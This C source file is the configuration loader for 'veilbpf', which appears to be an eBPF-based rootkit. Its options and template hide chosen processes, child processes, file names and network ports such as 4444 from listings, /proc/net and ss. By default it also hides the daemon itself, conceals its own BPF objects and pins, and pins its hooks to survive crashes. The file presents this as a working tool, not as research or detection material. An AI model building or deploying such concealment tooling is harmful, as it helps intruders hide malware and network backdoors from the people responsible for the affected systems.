#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <errno.h>
#include <ctype.h>
#include <sys/stat.h>
#include <sys/types.h>

#include "veilbpf.h"

static char *trim(char *s)
{
	char *e;

	while (*s && isspace((unsigned char)*s))
		s++;
	e = s + strlen(s);
	while (e > s && isspace((unsigned char)e[-1]))
		*--e = 0;
	return s;
}

void cfg_defaults(struct veilbpf_config *cfg)
{
	memset(cfg, 0, sizeof(*cfg));
	cfg->hide_children = 1;
	cfg->hide_self = 1;
	cfg->pin = 1;
	cfg->stealth = 1;
	snprintf(cfg->pin_dir, sizeof(cfg->pin_dir), "%s", VEILBPF_PIN_DIR);
}

static int parse_bool(const char *v)
{
	return (!strcasecmp(v, "1") || !strcasecmp(v, "yes") ||
		!strcasecmp(v, "true") || !strcasecmp(v, "on"));
}

static void split_list(char *v, int (*cb)(char *tok, void *arg), void *arg)
{
	char *save = NULL;

	for (char *t = strtok_r(v, ", \t", &save); t;
	     t = strtok_r(NULL, ", \t", &save)) {
		if (*t)
			cb(t, arg);
	}
}

static int add_pid(char *tok, void *arg)
{
	struct veilbpf_config *cfg = arg;
	char *end = NULL;
	unsigned long p = strtoul(tok, &end, 10);

	if (!end || *end || p == 0 || p > 0x7fffffff || cfg->npids >= MAX_PIDS)
		return 0;
	cfg->pids[cfg->npids++] = (unsigned int)p;
	return 0;
}

static int add_comm(char *tok, void *arg)
{
	struct veilbpf_config *cfg = arg;

	if (cfg->ncomms >= MAX_COMMS)
		return 0;
	snprintf(cfg->comms[cfg->ncomms], COMM_LEN, "%s", tok);
	cfg->ncomms++;
	return 0;
}

static int add_name(char *tok, void *arg)
{
	struct veilbpf_config *cfg = arg;

	if (cfg->nnames >= MAX_NAMES)
		return 0;
	snprintf(cfg->names[cfg->nnames], NAME_LEN, "%s", tok);
	cfg->nnames++;
	return 0;
}

static int add_port(char *tok, void *arg)
{
	struct veilbpf_config *cfg = arg;
	char *end = NULL;
	unsigned long p = strtoul(tok, &end, 10);

	if (!end || *end || p == 0 || p > 65535 || cfg->nports >= MAX_PORTS)
		return 0;
	cfg->ports[cfg->nports++] = (unsigned int)p;
	return 0;
}

int cfg_assign(struct veilbpf_config *cfg, const char *key, char *val)
{
	if (!strcmp(key, "hide_pid") || !strcmp(key, "hide_pids")) {
		split_list(val, add_pid, cfg);
	} else if (!strcmp(key, "hide_comm") || !strcmp(key, "hide_comms")) {
		split_list(val, add_comm, cfg);
	} else if (!strcmp(key, "hide_name") || !strcmp(key, "hide_names")) {
		split_list(val, add_name, cfg);
	} else if (!strcmp(key, "hide_port") || !strcmp(key, "hide_ports")) {
		split_list(val, add_port, cfg);
	} else if (!strcmp(key, "hide_children")) {
		cfg->hide_children = parse_bool(val);
	} else if (!strcmp(key, "hide_self")) {
		cfg->hide_self = parse_bool(val);
	} else if (!strcmp(key, "pin")) {
		cfg->pin = parse_bool(val);
	} else if (!strcmp(key, "stealth")) {
		cfg->stealth = parse_bool(val);
	} else if (!strcmp(key, "comm_alias")) {
		snprintf(cfg->comm_alias, sizeof(cfg->comm_alias), "%s", val);
	} else if (!strcmp(key, "pin_dir")) {
		snprintf(cfg->pin_dir, sizeof(cfg->pin_dir), "%s", val);
	} else {
		return -ENOENT;
	}
	return 0;
}

int cfg_load(struct veilbpf_config *cfg, const char *path)
{
	FILE *f = fopen(path, "r");
	char line[1024];
	int lineno = 0;

	if (!f)
		return -errno;
	cfg_defaults(cfg);
	while (fgets(line, sizeof(line), f)) {
		char *s, *eq, *key, *val;

		lineno++;
		s = trim(line);
		if (!*s || *s == '#')
			continue;
		eq = strchr(s, '=');
		if (!eq) {
			fprintf(stderr, "veilbpf: %s:%d: ignoring malformed line\n",
				path, lineno);
			continue;
		}
		*eq = 0;
		key = trim(s);
		val = trim(eq + 1);
		if (cfg_assign(cfg, key, val) == -ENOENT)
			fprintf(stderr, "veilbpf: %s:%d: unknown key '%s'\n",
				path, lineno, key);
	}
	fclose(f);
	return 0;
}

int cfg_write_template(const char *path)
{
	FILE *f = fopen(path, "wx");
	const char *tpl =
"# veilbpf configuration\n"
"#\n"
"# hide_pid   = 1234,5678      process IDs to hide (comma/space separated)\n"
"# hide_comm  = agent          processes whose comm matches are hidden,\n"
"#                             tracked dynamically by the daemon\n"
"# hide_name  = secret.txt     basenames hidden from directory listing\n"
"#                             (and from open/stat when BPF LSM is active)\n"
"# hide_port  = 4444           TCP/UDP ports hidden from /proc/net/* and ss\n"
"# hide_children = yes         also hide descendants of hidden processes\n"
"# hide_self     = yes         hide the veilbpf daemon itself\n"
"# pin           = yes         pin BPF links to bpffs (survive daemon crash)\n"
"# stealth       = yes         hide own BPF objects/pins/readlink at kernel level\n"
"# pin_dir       = /sys/fs/bpf/veilbpf\n"
"\n"
"# Example:\n"
"# hide_comm = my_agent\n"
"# hide_name = secret.txt\n"
"# hide_port = 4444\n"
"pin = yes\n"
"stealth = yes\n"
"hide_children = yes\n"
"hide_self = yes\n";

	if (!f)
		return errno == EEXIST ? 1 : -errno;
	fputs(tpl, f);
	fclose(f);
	chmod(path, 0644);
	return 0;
}
